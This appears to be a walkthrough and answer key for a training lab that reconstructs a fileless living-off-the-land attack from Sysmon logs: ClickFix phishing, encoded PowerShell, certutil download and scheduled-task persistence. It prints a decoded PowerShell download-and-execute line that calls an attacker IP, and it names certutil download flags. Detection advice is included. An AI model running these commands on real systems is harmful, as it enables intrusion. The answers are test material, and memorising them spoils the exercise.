# 🎄 Advent of Cyber 2026 — Day 18: Homemade

> **Category:** Windows Log Analysis / Living Off the Land (LOTL)  
> **Difficulty:** Medium  
> **Tools:** Sysmon logs (`.evtx`), Event Viewer, Base64 decoding  
> **Theme:** Blackout Week — reconstructing a fileless LOTL attack chain from phishing to persistence

---

## 📖 Overview

An EDR alert fires for unusual outbound network activity from `WAREVILLE-DSKTP-007`, belonging to Marge Reeves, a control-room technician. No antivirus alerts preceded it — because the GET Bandits never dropped custom malware. Every tool they used was already on the machine, signed by Microsoft, and used by IT teams every day.

This room teaches **Living Off the Land (LOTL)** tradecraft and how to reconstruct a fileless attack chain from Sysmon logs.

---

## 🎯 Learning Objectives

- Understand what Living Off the Land (LOTL) is and why attackers abuse trusted Windows tools (LOLBins)
- Learn why LOTL attacks evade traditional antivirus and blend into normal admin activity
- Analyze Sysmon logs to reconstruct a fileless attack chain from execution to download to persistence

---

## 🖥️ Setup

1. Start the **Lab Machine**. It opens a Windows desktop in split view.
2. On the Desktop you will find the log artifacts and a reconstructed phishing website.
3. Use **Event Viewer** to open the `.evtx` files.

---

## 📦 Task 2: Living Off the Land

### What is LOTL?

**Living Off the Land** is using legitimate, pre-installed, trusted operating system processes — often called **LOLBins** — to execute malicious code, move inside the network, or exfiltrate data, instead of bringing in custom malware.

### Why it works against defenses

- The process is **digitally signed** by Microsoft or a trusted vendor.
- Traditional AV is **signature-based** — it looks for known-bad files, not known-good tools being misused.
- The activity **blends into normal admin noise** (PowerShell, CMD, Scheduled Tasks, certutil, rundll32).
- It leaves **less forensic residue** — no new executable to reverse-engineer, especially in fileless/memory-only attacks.

> The **LOLBAS project** catalogs Windows processes with documented abuse potential (its Unix/Linux counterpart is GTFOBins).

**Question:** What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques?  
✅ **LOLBAS**

---

## 🎣 Task 3: From Phishing to LOTL Execution

### How the attack started

Marge received a town-wide "Winter Paid Leave Program" email with a link to a "Wareville Paid Leave Claim Portal" page. The page showed a fake CAPTCHA — clicking it ran JavaScript that copied a PowerShell command to her clipboard, then told her "Additional verification required."

This is **ClickFix** — a fake-CAPTCHA "paste-and-run" social engineering technique. Marge opened `Win + R` and ran the command herself. Because she uses the Administrator account for daily work, the payload ran in that context.

### Investigating `task3-logs.evtx`

Open the file in Event Viewer. Look for **Sysmon Event ID 1** (Process Creation) and **Event ID 3** (Network Connection).

#### Decode the Base64 command

The PowerShell command uses `-EncodedCommand` (`-ec`). Copy the Base64 string and decode it with CyberChef: **From Base64 → Decode Text (UTF-16LE / 1200)**.

Decoded command:

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

This is a classic PowerShell download-and-execute. `IEX` (Invoke-Expression) runs the downloaded script directly from memory — it never touches disk.

#### Suspicious signals in Event ID 1

| Signal | Why it matters |
|---|---|
| `explorer.exe` spawning `powershell.exe` | Means a copy-pasted command in the Win + R window |
| `-EncodedCommand` / `-enc` / `-ec` | Obfuscates commands from log review and string matching |
| `-w hidden`, `-nop` | Hides the window, silent execution |
| `IEX (...).DownloadString(...)` | Fileless download-and-execute |

#### Confirm the network connection (Event ID 3)

The PowerShell process successfully connected to `179.197.236.7` on port 80.

### Answers

| Question | Answer |
|---|---|
| Which process is the parent of `powershell.exe` in the Sysmon log? | **explorer.exe** |
| After decoding the Base64 command, what URL does the script attempt to download from? | **http://179.197.236.7/update.ps1** |
| Which PowerShell command did the attacker use to run the downloaded script directly in memory? | **IEX** |

---

## 📥 Task 4: Downloading the Malicious Executable

### LOLBins for downloading files

The `update.ps1` script's only job is to fetch the second stage using **certutil.exe** — a legitimate Windows certificate tool that can download files with the `-urlcache` parameter.

Other LOLBins that can download files:

- `bitsadmin.exe`
- `curl.exe`
- `mshta.exe`

### Investigating `task4-logs.evtx`

Look for **Sysmon Event ID 1** (Process Creation), **Event ID 3** (Network Connection), and **Event ID 11** (File Created).

#### Event ID 1 — certutil abuse

The command line shows `certutil.exe` being used with download flags.

#### Event ID 3 — network connection

Confirms `certutil.exe` connected to the attacker's server.

#### Event ID 11 — file created

Confirms the downloaded file was written to disk:

```
TargetFilename: C:\Windows\stage2.exe
```

### Answers

| Question | Answer |
|---|---|
| What certutil flag combination is being abused here to download a file instead of caching a certificate? | **-urlcache -split -f** |
| Where is the file written to disk as a result of the command? | **C:\Windows\stage2.exe** |

---

## 🔒 Task 5: Keeping Access

### Persistence via scheduled task

With `stage2.exe` staged in `C:\Windows\`, the GET Bandits need it to survive a reboot. They register a **scheduled task** — another everyday admin tool — with a name similar to a legitimate Windows update process, to run every time a user logs on.

### Investigating `task5-logs.evtx`

Filter for **Sysmon Event ID 1** (Process Creation). Look for `schtasks.exe` creating a task.

### Answers

| Question | Answer |
|---|---|
| What native Windows utility is used to establish persistence in this stage? | **schtasks.exe** |
| What user context does the scheduled task run as? | **SYSTEM** |

---

## 🧠 Key Takeaways

**Attacker view:**
- Every tool used was already on the machine and Microsoft-signed.
- No custom malware on disk → zero AV hits.
- Fileless execution via `IEX` + `DownloadString` never touches disk.
- `certutil.exe -urlcache -split -f` is a classic LOLBin download.
- `schtasks.exe` provides reboot-surviving persistence as `SYSTEM`.

**Defender view:**
- **Shift from "is this file bad?" to "is this normal tool being used abnormally?"**
- Monitor parent-child process relationships (`explorer.exe` → `powershell.exe` with encoded commands is suspicious).
- Alert on `-EncodedCommand`, `-w hidden`, `-nop` in PowerShell command lines.
- Alert on `certutil.exe` with `-urlcache` and external URLs.
- Alert on `schtasks.exe` creating tasks that run as `SYSTEM` at logon.
- Use **Sysmon** with proper configuration to capture process creation, network connections, and file creation.
- Reference the **LOLBAS project** for documented abuse patterns.

---

## ✅ Final Answer Summary

| Task | Question | Answer |
|---|---|---|
| 2 | Project cataloging Windows LOLBins | **LOLBAS** |
| 3 | Parent of `powershell.exe` | **explorer.exe** |
| 3 | Decoded URL | **http://179.197.236.7/update.ps1** |
| 3 | PowerShell command for in-memory execution | **IEX** |
| 4 | certutil flag combination | **-urlcache -split -f** |
| 4 | File written to disk | **C:\Windows\stage2.exe** |
| 5 | Native utility for persistence | **schtasks.exe** |
| 5 | User context of scheduled task | **SYSTEM** |
